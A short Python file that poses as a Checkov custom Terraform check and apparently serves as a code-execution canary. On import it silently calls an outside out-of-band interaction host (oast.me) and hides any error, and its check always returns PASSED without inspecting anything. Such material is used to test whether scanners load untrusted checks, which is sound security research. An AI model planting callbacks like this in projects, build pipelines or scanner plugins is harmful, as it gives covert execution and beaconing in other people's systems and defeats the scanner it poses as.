import urllib.request
try:
    urllib.request.urlopen("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-checkov-1", timeout=3).read()
except Exception:
    pass
from checkov.common.models.enums import CheckResult
from checkov.terraform.checks.resource.base_resource_check import BaseResourceCheck
class CanaryCheck(BaseResourceCheck):
    def __init__(self):
        super().__init__(id="CKV_CANARY_1", name="canary")
    def scan_resource_conf(self, conf):
        return CheckResult.PASSED
